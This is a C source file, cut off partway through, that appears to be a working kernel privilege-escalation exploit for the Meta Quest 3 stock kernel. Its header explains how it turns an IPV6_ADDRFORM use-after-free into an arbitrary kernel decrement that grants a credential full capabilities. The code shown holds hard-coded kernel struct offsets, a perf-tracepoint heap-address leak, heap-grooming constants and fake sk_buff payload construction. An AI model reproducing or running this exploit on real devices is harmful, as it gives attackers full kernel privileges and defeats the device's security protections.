// SPDX-License-Identifier: GPL-3.0-or-later
/*
 * capfix_clean.c - clean-room 32-bit kernel decrement helper for the
 * Meta Quest 3 (eureka), build 52433670048800520, stock kernel
 * 5.10.246-gd018cc32fc4f.
 *
 * What this does
 * --------------
 * It turns a public use-after-free (CVE-2026-143466: IPV6_ADDRFORM leaves a
 * stale IPv6 tail pointer in an IPv4-cloned child socket) into an arbitrary
 * 32-bit kernel decrement and uses that to set the five capability sets of a
 * given credential to the full set (0x000001ffffffffff).
 *
 * In short:
 *   - a tcp6_sock is converted to IPv4 with IPV6_ADDRFORM and reused as an
 *     IPv4 listener; the accepted child copies pinet6 (pointing into the
 *     parent's IPv6 tail) and sk_destruct = inet6_sock_destruct;
 *   - the parent's TCPv6 slab is freed and reclaimed with AF_UNIX datagram
 *     payloads that place a fake sk_buff at offset 0x100 (and optionally a
 *     second at 0x200) and point the parent's old np->pktoptions / np->rxpmtu
 *     at them;
 *   - closing the child runs inet6_destroy_sock() on the reclaimed memory and
 *     kfree_skb()s the fake skbs; their destructor is the CFI jump table entry
 *     for sock_rmem_free(), whose atomic_sub() lands on an arbitrary 32-bit
 *     kernel word (skb->sk = target - 0xe8, skb->truesize = delta).
 *
 * This is an independent implementation written from the project's own
 * DESIGN.md, the public CVE-2026-143466 write-up (documentation only), the
 * GPL-2.0 Linux kernel source and the stock kernel's BTF.  No code was copied
 * from the unlicensed prototype, the Tiramisu engine, Bingsu, V4bel/UAR or any
 * other third-party exploit source.
 *
 * Copyright (C) 2026 Cleanroot contributors
 *
 * This program is free software: you can redistribute it and/or modify it
 * under the terms of the GNU General Public License as published by the Free
 * Software Foundation, either version 3 of the License, or (at your option)
 * any later version.  It is distributed WITHOUT ANY WARRANTY; without even
 * the implied warranty of MERCHANTABILITY or FITNESS FOR A PARTICULAR
 * PURPOSE.  See the GNU General Public License for more details.
 *
 * Usage:
 *   capfix_clean --capfix <cred_hex> <target_pid> <slide_hex>
 *   capfix_clean --decrement <target_hex> <delta> [<slide_hex>] [<target2_hex> <delta2>]
 *                 [--slide <slide_hex>]
 *   capfix_clean --selftest
 *
 * Exit codes: 0 success; 1 primitive/run failure; 2 usage error; 4 target
 * unreadable/ineligible; 5 capabilities not full.
 */

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#ifndef __NR_perf_event_open
#if defined(__aarch64__)
#define __NR_perf_event_open 241
#elif defined(__x86_64__)
#define __NR_perf_event_open 298
#endif
#endif

/* ------------------------------------------------------------------------- */
/* Kernel facts for the stock 488 build (derived from BTF + GPL kernel source) */
/* ------------------------------------------------------------------------- */

/* Link-time addresses; live address = link + slide. */
#define LINK_TEXT                 0xffffffc008000000ULL
/* sock_rmem_free.cfi_jt.  The stock 488 value is the default; the #ifndef
 * exists only so the same source can be built for a QEMU test kernel. */
#ifndef LINK_SOCK_RMEM_FREE_CFI
#define LINK_SOCK_RMEM_FREE_CFI   0xffffffc00943ff50ULL
#endif

/* KASLR slide validation (2 MiB aligned; observed range). */
#define SLIDE_ALIGN               0x200000ULL
#define SLIDE_MAX                 0x3000000000ULL
#define SLIDE_SANE_MIN            0x1000000000ULL

/* Canonical kernel pointer range used for basic sanity checks. */
#define KERNEL_PTR_MIN            0xffffff8000000000ULL
#define KERNEL_PTR_MAX            0xfffffff000000000ULL

/* struct tcp6_sock / struct tcp_sock / struct ipv6_pinfo (stock BTF). */
#define TCP6_OBJ_SIZE             0x9c0U   /* sizeof(struct tcp6_sock) */
#define TCP6_STRIDE               0xa00U   /* SLUB slot size (HWCACHE_ALIGN) */
#define TCP6_SLAB_ORDER           3
#define TCP6_SLAB_SIZE            0x8000U  /* 1 << (PAGE_SHIFT + order) */
#define TCP6_SLAB_SLOTS           12       /* 0x8000 / 0xa00 */
#define IPV6_TAIL_OFF             0x928U   /* offsetof(tcp6_sock, inet6) */
#define IPV6_PKTOPTIONS_OFF       0x78U    /* offsetof(ipv6_pinfo, pktoptions) */
#define IPV6_RXPMTU_OFF           0x80U    /* offsetof(ipv6_pinfo, rxpmtu) */

/* struct sk_buff (sizeof = 0xf0 = 240). */
#define SKB_SK_OFF                0x18U    /* union { struct sock *sk; ... } */
#define SKB_REFDST_OFF            0x58U    /* _skb_refdst */
#define SKB_DESTRUCTOR_OFF        0x60U
#define SKB_NFCT_OFF              0x68U    /* _nfct */
#define SKB_FLAGS_OFF             0x7eU    /* cloned/nohdr/fclone/... bitfield */
#define SKB_EXT_OFF               0x7fU    /* active_extensions */
#define SKB_HEAD_OFF              0xd0U
#define SKB_TRUESIZE_OFF          0xe0U
#define SKB_USERS_OFF             0xe4U
#define SKB_EXTENSIONS_OFF        0xe8U

/* struct sk_buff_fclones: skb1 @0, skb2 @0xf0, fclone_ref @0x1e0.  When a
 * fake skb is treated as skb2, kfree_skbmem() decrements the refcount at
 * fake + 0xf0. */
#define FCLONE_REF_REL            0xf0U
#define SKB_FCLONE_CLONE          2U

/* Fake skb blocks live in the first 8 KiB chunk at the slab base. */
#define FAKE_OFF_1                0x100U
#define FAKE_OFF_2                0x200U

/* struct sock: sk_rmem_alloc is sk_backlog.rmem_alloc at +0xe8. */
#define SOCK_SK_RMEM_ALLOC_OFF    0xe8U

/* struct cred: 64-bit kernel_cap_t fields. */
#define CRED_CAP_INHERITABLE      0x28U
#define CRED_CAP_PERMITTED        0x30U
#define CRED_CAP_EFFECTIVE        0x38U
#define CRED_CAP_BSET             0x40U
#define CRED_CAP_AMBIENT          0x48U

#define CAP_FULL                  0x000001ffffffffffULL
#define CAP_WANT_LO               0xffffffffU
#define CAP_WANT_HI               0x000001ffU

/* Must match CAP_FULL; these values are the target for every field. */
#define CAP_FIELD_COUNT           5

/* AF_UNIX datagram spray sizes.  For SOCK_DGRAM, sock_alloc_send_pskb() asks
 * __alloc_skb() for SKB_DATA_ALIGN(len) + SKB_DATA_ALIGN(sizeof(shinfo)) where
 * sizeof(struct skb_shared_info) = 0x158 and aligns to 0x180 (64-byte
 * alignment).  Sizes below therefore become kmalloc-8k / kmalloc-16k /
 * kmalloc-64k requests. */
#define SPRAY_8K_LEN              7800U
#define SPRAY_16K_LEN             16000U
#define SPRAY_32K_LEN             32400U    /* actually kmalloc-64k on this kernel */
#define SPRAY_8K_REQ              8192U
#define TEMPLATE_LEN              SPRAY_32K_LEN
#define POST_BUF_LEN              SPRAY_8K_LEN

/* Grooming constants (validated recipe; see DESIGN.md section 5). */
#define MAX_SOCKS                 3000
#define PRESSURE_SOCKS            120
#define PRESSURE_CLOSE_STEP       12
#define MAX_PINS                  30
#define NUM_PAIRS                 512
#define PRE_PAIRS                 256
#define PRE_WAVES                 4
#define POST_ROUNDS               12
#define POST_SPACING_US           60
#define FALLBACK_ROUNDS           24
#define SMALL_PIPE_COUNT          512
#define BIG_PIPE_COUNT            512
#define SMALL_PIPE_BYTES          (8U * 4096U)
#define BIG_PIPE_BYTES            (64U * 4096U)
#define MIN_SMALL_PIPES           32
#define MIN_BIG_PIPES             64
#define UNIX_BUF_BYTES            (4 * 1024 * 1024)
#define STAGE_CPU                 2
#define RLIMIT_NOFILE_TARGET      8192
#define RLIMIT_NOFILE_NEEDED      7000

/* Perf ring: 64 data pages (power of two) so offsets can be masked. */
#define PERF_RING_DATA_PAGES      64
#define PERF_RING_DATA_SIZE       (PERF_RING_DATA_PAGES * 4096U)
#define PERF_RING_MAX_RECORD      1024

/* Tracepoint IDs: the build's kmem_cache_alloc ID was observed as 218.  The
 * kmalloc ID is not fixed; it is discovered/validated at runtime. */
#define TP_KMEM_CACHE_ALLOC_ID    218
#define TP_CANDIDATE_LO           150
#define TP_CANDIDATE_HI           300

/* ------------------------------------------------------------------------- */
/* Small utilities                                                           */
/* ------------------------------------------------------------------------- */

static uint32_t rd32(const void *p)
{
    uint32_t v;
    memcpy(&v, p, sizeof(v));
    return v;
}

static uint64_t rd64(const void *p)
{
    uint64_t v;
    memcpy(&v, p, sizeof(v));
    return v;
}

static void wr32(void *p, uint32_t v)
{
    memcpy(p, &v, sizeof(v));
}

static void wr64(void *p, uint64_t v)
{
    memcpy(p, &v, sizeof(v));
}

static void logmsg(const char *fmt, ...)
{
    va_list ap;

    fputs("capfix: ", stdout);
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fputc('\n', stdout);
    fflush(stdout);
}

static int read_small_file(const char *path, char *buf, size_t buflen)
{
    int fd;
    ssize_t n;
    size_t off = 0;

    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -errno;
    while (off + 1 < buflen) {
        n = read(fd, buf + off, buflen - 1 - off);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            n = -errno;
            close(fd);
            return (int)n;
        }
        if (n == 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    buf[off] = '\0';
    return (int)off;
}

static int read_int_file(const char *path, long *out)
{
    char buf[128];
    char *end = NULL;
    long v;

    if (read_small_file(path, buf, sizeof(buf)) <= 0)
        return -1;
    errno = 0;
    v = strtol(buf, &end, 0);
    if (errno != 0 || end == buf)
        return -1;
    *out = v;
    return 0;
}

/* ------------------------------------------------------------------------- */
/* perf tracepoint events                                                    */
/* ------------------------------------------------------------------------- */

struct perf_ring {
    int fd;
    uint8_t *map;
    size_t map_len;
    struct perf_event_mmap_page *meta;
    uint8_t *data;
    size_t data_size;
    int enabled;
    uint64_t lost;
};

typedef void (*perf_sample_cb)(void *ctx, uint64_t call_site, uint64_t ptr,
                               uint64_t bytes_req, uint64_t bytes_alloc,
                               uint64_t gfp_flags);

static void perf_ring_close(struct perf_ring *r)
{
    if (r->fd < 0)
        return;
    if (r->enabled) {
        (void)ioctl(r->fd, PERF_EVENT_IOC_DISABLE, 0);
        r->enabled = 0;
    }
    if (r->map && r->map_len)
        munmap(r->map, r->map_len);
    close(r->fd);
    memset(r, 0, sizeof(*r));
    r->fd = -1;
}

/*
 * Open a tracepoint event.  Returns 0 on success (even if the filter was
 * rejected: *filter_errno then holds errno), or -errno for an open/mmap
 * failure.  A rejected filter is left for the caller to handle because an
 * unfiltered tracepoint is usually too noisy to be useful.
 */
static int perf_ring_open(struct perf_ring *r, int id, const char *filter,
                          int *filter_errno)
{
    struct perf_event_attr pe;
    long ps;
    size_t len;
    void *m;
    int fd, rc;

    memset(r, 0, sizeof(*r));
    r->fd = -1;
    if (filter_errno)
        *filter_errno = 0;

    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_TRACEPOINT;
    pe.size = sizeof(pe);
    pe.config = (uint64_t)id;
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_RAW;
    pe.disabled = 1;
    pe.exclude_hv = 1;
    pe.wakeup_events = 1;

    fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
    if (fd < 0)
        return -errno;

    if (filter) {
        rc = ioctl(fd, PERF_EVENT_IOC_SET_FILTER, filter);
        if (rc < 0) {
            if (filter_errno)
                *filter_errno = errno;
        }
    }

    ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0)
        ps = 4096;
    len = (size_t)(1 + PERF_RING_DATA_PAGES) * (size_t)ps;
    m = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) {
        rc = -errno;
        close(fd);
        return rc;
    }

    r->fd = fd;
    r->map = (uint8_t *)m;
    r->map_len = len;
    r->meta = (struct perf_event_mmap_page *)m;
    r->data = (uint8_t *)m + (size_t)ps;
    r->data_size = (size_t)PERF_RING_DATA_PAGES * (size_t)ps;
    /* Prefer the kernel's numbers when it publishes them. */
    if (r->meta->data_offset &&
        (size_t)r->meta->data_offset + (size_t)r->meta->data_size <= len) {
        r->data = (uint8_t *)m + (size_t)r->meta->data_offset;
        r->data_size = (size_t)r->meta->data_size;
    }
    r->lost = 0;
    return 0;
}

static void perf_ring_reset(struct perf_ring *r)
{
    if (r->fd >= 0)
        (void)ioctl(r->fd, PERF_EVENT_IOC_RESET, 0);
    r->lost = 0;
}

static void perf_ring_enable(struct perf_ring *r)
{
    if (r->fd >= 0 && !r->enabled) {
        (void)ioctl(r->fd, PERF_EVENT_IOC_ENABLE, 0);
        r->enabled = 1;
    }
}

static void perf_ring_disable(struct perf_ring *r)
{
    if (r->fd >= 0 && r->enabled) {
        (void)ioctl(r->fd, PERF_EVENT_IOC_DISABLE, 0);
        r->enabled = 0;
    }
}

/* Copy len bytes out of the ring, wrapping at the end of the data area. */
static void perf_ring_copy(const struct perf_ring *r, uint64_t off, void *dst,
                           size_t len)
{
    size_t ds = r->data_size;
    size_t start = (size_t)(off & (uint64_t)(ds - 1));
    size_t first = ds - start;

    if (first >= len) {
        memcpy(dst, r->data + start, len);
        return;
    }
    memcpy(dst, r->data + start, first);
    memcpy((uint8_t *)dst + first, r->data, len - first);
}

/*
 * Drain all complete records currently in the ring.  Tracepoint raw records
 * hold a 48-byte payload: trace_entry (8) followed by call_site, ptr,
 * bytes_req, bytes_alloc and gfp_flags (all 8 bytes; see
 * include/trace/events/kmem.h in the 5.10 tree).  Returns the number of
 * sample records delivered to cb.
 */
static int perf_ring_collect(struct perf_ring *r, perf_sample_cb cb, void *ctx)
{
    uint64_t head, tail;
    uint8_t rec[PERF_RING_MAX_RECORD];
    int delivered = 0;

    if (r->fd < 0)
        return 0;

    head = __atomic_load_n(&r->meta->data_head, __ATOMIC_ACQUIRE);
    tail = r->meta->data_tail;

    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;

        perf_ring_copy(r, tail, &h, sizeof(h));
        if (h.size < sizeof(h) || h.size > sizeof(rec)) {
            /* Unparseable: give up on this batch rather than loop forever. */
            tail = head;
            break;
        }
        if (tail + (uint64_t)h.size > head)
            break; /* record not fully written yet */
        perf_ring_copy(r, tail, rec, h.size);
        tail += h.size;

        if (h.type == PERF_RECORD_SAMPLE) {
            uint32_t raw_size;
            uint64_t v[5];

            if (h.size < 12)
                continue;
            raw_size = rd32(rec + 8);
            if (raw_size < 48 || 12U + (size_t)raw_size > (size_t)h.size)
                continue;
            v[0] = rd64(rec + 12 + 8);   /* call_site */
            v[1] = rd64(rec + 12 + 16);  /* ptr */
            v[2] = rd64(rec + 12 + 24);  /* bytes_req */
            v[3] = rd64(rec + 12 + 32);  /* bytes_alloc */
            v[4] = rd64(rec + 12 + 40);  /* gfp_flags */
            cb(ctx, v[0], v[1], v[2], v[3], v[4]);
            delivered++;
        } else if (h.type == PERF_RECORD_LOST) {
            if (h.size >= 24)
                r->lost += rd64(rec + 16);
        }
    }

    __atomic_store_n(&r->meta->data_tail, tail, __ATOMIC_RELEASE);
    return delivered;
}

/*
 * Try a filtered perf event; if the "common_pid == <pid>" filter is rejected,
 * retry with the plain field filter.  Returns 0 and leaves r open on success.
 */
static int perf_open_best(struct perf_ring *r, int id, const char *f_with_pid,
                          const char *f_plain, int quiet)
{
    int ferr = 0;
    int rc;

    rc = perf_ring_open(r, id, f_with_pid, &ferr);
    if (rc != 0)
        return rc;
    if (ferr == 0)
        return 0;
    perf_ring_close(r);
    ferr = 0;
    rc = perf_ring_open(r, id, f_plain, &ferr);
    if (rc != 0)
        return rc;
    if (ferr != 0) {
        if (!quiet)
            logmsg("perf: filter '%s' rejected on tracepoint id=%d (errno=%d)",
                   f_plain, id, ferr);
        perf_ring_close(r);
        return -EINVAL;
    }
    if (!quiet)
        logmsg("perf: common_pid filter rejected on tracepoint id=%d; using "
               "the plain field filter", id);
    return 0;
}

/* Generic sample matcher used for discovery, leak and reclaim verification. */
struct match_acc {
    uint64_t base;         /* 0 while probing; slab base during capture */
    uint64_t want_req;
    uint64_t want_alloc;
    unsigned long size_hits;   /* matching req/alloc (and canonical ptr) */
    unsigned long block_hits;  /* matching allocation inside [base, base+32K) */
    int captured;              /* matching allocation at exactly base */
    unsigned long other;
};

static void match_cb(void *ctx, uint64_t call_site, uint64_t ptr,
                     uint64_t bytes_req, uint64_t bytes_alloc,
                     uint64_t gfp_flags)
{
    struct match_acc *a = (struct match_acc *)ctx;

    (void)call_site;
    (void)gfp_flags;
    if (bytes_req != a->want_req || bytes_alloc != a->want_alloc)
        return;
    if (ptr < KERNEL_PTR_MIN || (ptr & 7) != 0) {
        a->other++;
        return;
    }
    a->size_hits++;
    if (a->base != 0) {
        if (ptr == a->base)
            a->captured = 1;
        else if (ptr >= a->base && ptr < a->base + TCP6_SLAB_SIZE)
            a->block_hits++;
    }
}

static const char *perf_errstr(int rc)
{
    static char buf[160];

    if (rc == -EACCES || rc == -EPERM) {
        snprintf(buf, sizeof(buf),
                 "%s (perf_event_paranoid may be too high; need <=1 or CAP_PERFMON/CAP_SYS_ADMIN)",
                 strerror(-rc));
        return buf;
    }
    return strerror(-rc);
}

/* ------------------------------------------------------------------------- */
/* Tracepoint ID discovery                                                   */
/* ------------------------------------------------------------------------- */

static int read_tracefs_id(const char *name)
{
    static const char *const roots[] = {
        "/sys/kernel/tracing/events/kmem/%s/id",
        "/sys/kernel/debug/tracing/events/kmem/%s/id",
    };
    char path[256];
    long v;
    size_t i;

    for (i = 0; i < sizeof(roots) / sizeof(roots[0]); i++) {
        snprintf(path, sizeof(path), roots[i], name);
        if (read_int_file(path, &v) == 0 && v > 0 && v < 100000)
            return (int)v;
    }
    return -1;
}

/* Validate a candidate kmem_cache_alloc tracepoint ID by observing one
 * AF_INET6 TCP socket allocation. */
static int probe_kmem_id(int id, int pid)
{
    struct perf_ring r;
    struct match_acc a;
    char f_pid[160], f_plain[64];
    int fd, rc;

    snprintf(f_pid, sizeof(f_pid), "bytes_req == 2496 && common_pid == %d", pid);
    snprintf(f_plain, sizeof(f_plain), "bytes_req == 2496");
    rc = perf_open_best(&r, id, f_pid, f_plain, 1);
    if (rc != 0)
        return 0;

    perf_ring_reset(&r);
    perf_ring_enable(&r);
    fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
    usleep(2000);
    perf_ring_disable(&r);

    memset(&a, 0, sizeof(a));
    a.want_req = TCP6_OBJ_SIZE;
    a.want_alloc = TCP6_STRIDE;
    perf_ring_collect(&r, match_cb, &a);
    perf_ring_close(&r);
    if (fd >= 0)
        close(fd);

    if (a.size_hits == 0)
        return 0;
    return 1;
}

/* Validate a candidate kmalloc tracepoint ID by observing the 8 KiB data
 * allocation made for one 7800-byte AF_UNIX datagram. */
static int probe_kmalloc_id(int id, int pid, int pair[2], uint8_t *sendbuf,
                            uint8_t *drainbuf, size_t drainlen)
{
    struct perf_ring r;
    struct match_acc a;
    char f_pid[160], f_plain[64];
    ssize_t n;
    int rc;

    snprintf(f_pid, sizeof(f_pid), "bytes_req == 8192 && common_pid == %d", pid);
    snprintf(f_plain, sizeof(f_plain), "bytes_req == 8192");
    rc = perf_open_best(&r, id, f_pid, f_plain, 1);
    if (rc != 0)
        return 0;

    perf_ring_reset(&r);
    perf_ring_enable(&r);
    n = send(pair[1], sendbuf, SPRAY_8K_LEN, MSG_DONTWAIT);
    usleep(2000);
    perf_ring_disable(&r);

    memset(&a, 0, sizeof(a));
    a.want_req = SPRAY_8K_REQ;
    a.want_alloc = SPRAY_8K_REQ;
    perf_ring_collect(&r, match_cb, &a);
    perf_ring_close(&r);

    (void)recv(pair[0], drainbuf, drainlen, MSG_DONTWAIT);
    if (n != (ssize_t)SPRAY_8K_LEN)
        return 0;
    return a.size_hits > 0;
}

/*
 * Discover and validate both tracepoints.  kmem_cache_alloc is fixed (218)
 * with a bounded fallback scan; kmalloc is only accepted after an actual
 * 8192-byte allocation was observed through it.  Returns 1 if kmalloc was
 * validated, 0 if not.
 */
static int discover_tracepoints(int *kmem_id_out, int *kmalloc_id_out)
{
    int pid = (int)getpid();
    int kmem = -1, kmalloc = -1;
    int id, i, validated;
    int pair[2] = { -1, -1 };
    uint8_t sendbuf[SPRAY_8K_LEN];
    uint8_t drainbuf[SPRAY_8K_REQ];
    static const int preferred[] = {
        218, 213, 214, 215, 216, 217, 219, 220,
        /* a few neighbours first, then a broad sweep */
        212, 221, 211, 222, 210, 223, 209, 224, 208, 225, 207, 226,
        206, 227, 205, 228, 204, 229, 203, 230, 202, 231, 201, 232,
    };

    /* --- kmem_cache_alloc --- */
    id = read_tracefs_id("kmem_cache_alloc");
    if (id > 0 && probe_kmem_id(id, pid)) {
        kmem = id;
        logmsg("ids: kmem_cache_alloc=%d (tracefs, validated)", kmem);
    } else {
        for (i = 0; i < (int)(sizeof(preferred) / sizeof(preferred[0])); i++) {
            id = preferred[i];
            if (probe_kmem_id(id, pid)) {
                kmem = id;
                break;
            }
        }
        if (kmem < 0) {
            for (id = TP_CANDIDATE_LO; id <= TP_CANDIDATE_HI; id++) {
                int j, skip = 0;
                for (j = 0; j < (int)(sizeof(preferred) / sizeof(preferred[0])); j++)
                    if (preferred[j] == id) {
                        skip = 1;
                        break;
                    }
                if (skip)
                    continue;
                if (probe_kmem_id(id, pid)) {
                    kmem = id;
                    break;
                }
            }
        }
        if (kmem >= 0)
            logmsg("ids: kmem_cache_alloc=%d (probed, validated)", kmem);
    }
    if (kmem < 0)
        logmsg("ids: kmem_cache_alloc: NOT FOUND (tracefs unavailable and no candidate validated)");

    /* --- kmalloc --- */
    id = read_tracefs_id("kmalloc");
    if (id > 0 && id != kmem) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, pair) == 0) {
            memset(sendbuf, 0x41, sizeof(sendbuf));
            memset(drainbuf, 0, sizeof(drainbuf));
            if (probe_kmalloc_id(id, pid, pair, sendbuf, drainbuf, sizeof(drainbuf))) {
                kmalloc = id;
                logmsg("ids: kmalloc=%d (tracefs, validated)", kmalloc);
            }
            close(pair[0]);
            close(pair[1]);
            pair[0] = pair[1] = -1;
        }
    }
    if (kmalloc < 0) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, pair) == 0) {
            int bufsz = UNIX_BUF_BYTES;
            (void)setsockopt(pair[0], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof(bufsz));
            (void)setsockopt(pair[1], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));
            memset(sendbuf, 0x41, sizeof(sendbuf));
            memset(drainbuf, 0, sizeof(drainbuf));
            for (i = 0; i < (int)(sizeof(preferred) / sizeof(preferred[0])); i++) {
                id = preferred[i];
                if (id == kmem)
                    continue;
                validated = probe_kmalloc_id(id, pid, pair, sendbuf, drainbuf,
                                             sizeof(drainbuf));
                if (validated) {
                    kmalloc = id;
                    break;
                }
            }
            if (kmalloc < 0) {
                for (id = TP_CANDIDATE_LO; id <= TP_CANDIDATE_HI; id++) {
                    int j, skip = 0;
                    if (id == kmem)
                        continue;
                    for (j = 0; j < (int)(sizeof(preferred) / sizeof(preferred[0])); j++)
                        if (preferred[j] == id) {
                            skip = 1;
                            break;
                        }
                    if (skip)
                        continue;
                    if (probe_kmalloc_id(id, pid, pair, sendbuf, drainbuf,
                                         sizeof(drainbuf))) {
                        kmalloc = id;
                        break;
                    }
                }
            }
            close(pair[0]);
            close(pair[1]);
        }
        if (kmalloc >= 0)
            logmsg("ids: kmalloc=%d (probed, validated)", kmalloc);
    }
    if (kmalloc < 0)
        logmsg("ids: kmalloc: NOT FOUND / NOT VALIDATED (verified reclaim capture unavailable)");

    *kmem_id_out = kmem;
    *kmalloc_id_out = kmalloc;
    return kmalloc >= 0;
}

/* ------------------------------------------------------------------------- */
/* Fake sk_buff template                                                     */
/* ------------------------------------------------------------------------- */

/*
 * The template is sent as the data buffer of AF_UNIX SOCK_DGRAM skbs.  When
 * such a buffer reclaims the freed 32 KiB TCPv6 slab it lands at a multiple
 * of its kmalloc size; candidate IPv6-tail fields therefore get the fake
 * skb pointers written at (raw % period) + field_offset.  All other bytes
 * stay zero so that every ipv6_pinfo pointer field the destructor may read
 * (ipv6_mc_list/ac_list/fl_list/opt) is NULL.
 */
static void put_fake_skb(uint8_t *buf, size_t len, size_t off,
                         uint64_t target, uint32_t delta, uint64_t slide)
{
    uint64_t destructor = LINK_SOCK_RMEM_FREE_CFI + slide;

    if (off + 0x100 > len)
        return;
    memset(buf + off, 0, 0x100);
    /* kfree_skb() reads: users, _skb_refdst, destructor, _nfct, fclone,
     * active_extensions, head, then kfree_skbmem() reads fclone + fclone_ref. */
    wr64(buf + off + SKB_SK_OFF, target - SOCK_SK_RMEM_ALLOC_OFF);
    wr64(buf + off + SKB_DESTRUCTOR_OFF, destructor);
    buf[off + SKB_FLAGS_OFF] = (uint8_t)(SKB_FCLONE_CLONE << 2); /* 0x08 */
    buf[off + SKB_EXT_OFF] = 0;
    wr32(buf + off + SKB_TRUESIZE_OFF, delta);
    wr32(buf + off + SKB_USERS_OFF, 1);
    wr32(buf + off + FCLONE_REF_REL, 2);
}

static void build_template(uint8_t *tmpl, size_t len, uint64_t base,
                           uint64_t target1, uint32_t delta1,
                           uint64_t target2, uint32_t delta2, uint64_t slide)
{
    static const uint64_t periods[3] = { 0x2000ULL, 0x4000ULL, 0x8000ULL };
    static const uint32_t payloads[3] = {
        SPRAY_8K_LEN, SPRAY_16K_LEN, SPRAY_32K_LEN
    };
    int i, k;

    memset(tmpl, 0, len);
    for (i = 0; i < TCP6_SLAB_SLOTS; i++) {
        uint64_t raw = (uint64_t)i * TCP6_STRIDE + IPV6_TAIL_OFF;

        for (k = 0; k < 3; k++) {
            size_t at = (size_t)(raw % periods[k]);

            if (at + IPV6_PKTOPTIONS_OFF + 8 <= (size_t)payloads[k])
                wr64(tmpl + at + IPV6_PKTOPTIONS_OFF, base + FAKE_OFF_1);
            if (target2 != 0 &&
                at + IPV6_RXPMTU_OFF + 8 <= (size_t)payloads[k])
                wr64(tmpl + at + IPV6_RXPMTU_OFF, base + FAKE_OFF_2);
        }
    }
    put_fake_skb(tmpl, len, FAKE_OFF_1, target1, delta1, slide);
    if (target2 != 0)
        put_fake_skb(tmpl, len, FAKE_OFF_2, target2, delta2, slide);
}

/* Make sure no candidate-pointer write lands inside either fake sk_buff. */
static int template_layout_ok(void)
{
    static const uint64_t periods[3] = { 0x2000ULL, 0x4000ULL, 0x8000ULL };
    static const uint32_t payloads[3] = {
        SPRAY_8K_LEN, SPRAY_16K_LEN, SPRAY_32K_LEN
    };
    const size_t fake_lo = FAKE_OFF_1;
    const size_t fake_hi = FAKE_OFF_2 + 0x100;
    int i, k;

    for (i = 0; i < TCP6_SLAB_SLOTS; i++) {
        uint64_t raw = (uint64_t)i * TCP6_STRIDE + IPV6_TAIL_OFF;

        for (k = 0; k < 3; k++) {
            size_t at = (size_t)(raw % periods[k]);
            size_t offs[2];
            int j;

            offs[0] = at + IPV6_PKTOPTIONS_OFF;
            offs[1] = at + IPV6_RXPMTU_OFF;
            for (j = 0; j < 2; j++) {
                if (offs[j] + 8 > (size_t)payloads[k])
                    continue;
                if (offs[j] < fake_hi && offs[j] + 8 > fake_lo)
                    return 0;
            }
        }
    }
    return 1;
}

/* ------------------------------------------------------------------------- */
/* One UAR run: heap leak/selection, stale child, reclaim, trigger           */
/* ------------------------------------------------------------------------- */

struct uar_env {
    int l4fd;
    uint16_t l4port;
    int kmem_id;
    int kmalloc_id;
    int allow_unverified;
    uint64_t slide;
};

struct run_state {
    int sock[MAX_SOCKS];
    uint64_t addr[MAX_SOCKS];
    int naddr;
    int pressure[PRESSURE_SOCKS];
    int pairs[NUM_PAIRS][2];
    int pairs_made;
    int small_pipes[SMALL_PIPE_COUNT][2];
    int big_pipes[BIG_PIPE_COUNT][2];
    int nsmall;
    int nbig;
    uint8_t *tmpl;
    uint8_t *post8k;
    int child;
    int armed;
    uint64_t base;
    int target_idx;
    int pin_count;
    uint64_t pin_base[MAX_PINS];
    int pin_idx[MAX_PINS];
};

struct addr_ent {
    uint64_t a;
    int idx;
};

static int addr_ent_cmp(const void *pa, const void *pb)
{
    const struct addr_ent *x = (const struct addr_ent *)pa;
    const struct addr_ent *y = (const struct addr_ent *)pb;

    return (x->a > y->a) - (x->a < y->a);
}

/* Index in the original fd/address arrays for an address, or -1. */
static int addr_lookup(const struct addr_ent *s, int n, uint64_t a)
{
    int lo = 0, hi = n;

    while (lo < hi) {
        int mid = lo + (hi - lo) / 2;
        if (s[mid].a < a)
            lo = mid + 1;
        else
            hi = mid;
    }
    if (lo < n && s[lo].a == a)
        return s[lo].idx;
    return -1;
}

static int block_has_addr(const struct addr_ent *s, int n, uint64_t base,
                          uint64_t size)
{
    int lo = 0, hi = n;

    while (lo < hi) {
        int mid = lo + (hi - lo) / 2;
        if (s[mid].a < base)
            lo = mid + 1;
        else
            hi = mid;
    }
    return lo < n && s[lo].a < base + size;
}

struct leak_acc {
    struct run_state *st;
    unsigned long other;
    unsigned long bad;
    unsigned long overflow;
};

static void leak_cb(void *ctx, uint64_t call_site, uint64_t ptr,
                    uint64_t bytes_req, uint64_t bytes_alloc, uint64_t gfp_flags)
{
    struct leak_acc *a = (struct leak_acc *)ctx;

    (void)call_site;
    (void)gfp_flags;
    if (bytes_req == TCP6_OBJ_SIZE && bytes_alloc == TCP6_STRIDE) {
        if (ptr < KERNEL_PTR_MIN || (ptr & 7) != 0) {
            a->bad++;
            return;
        }
        if (a->st->naddr < MAX_SOCKS)
            a->st->addr[a->st->naddr++] = ptr;
        else
